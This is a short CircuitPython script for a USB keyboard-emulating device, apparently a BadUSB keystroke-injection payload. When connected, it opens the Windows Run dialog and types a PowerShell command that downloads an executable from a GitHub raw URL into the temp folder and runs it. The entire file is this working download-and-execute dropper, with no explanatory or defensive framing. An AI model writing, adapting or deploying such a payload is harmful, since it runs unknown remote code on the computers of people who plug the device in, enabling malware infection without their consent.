import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

time.sleep(1)

kbd.send(Keycode.WINDOWS, Keycode.R)
time.sleep(0.1)

powershell_command = (
    'powershell -Command "Invoke-WebRequest '
    '\'https://github.com/dearthrov/flfss/raw/refs/heads/main/file.exe\' -OutFile $env:TEMP\\file.exe; '
    'Start-Process $env:TEMP\\file.exe"'
)

layout.write(powershell_command)
kbd.send(Keycode.ENTER)

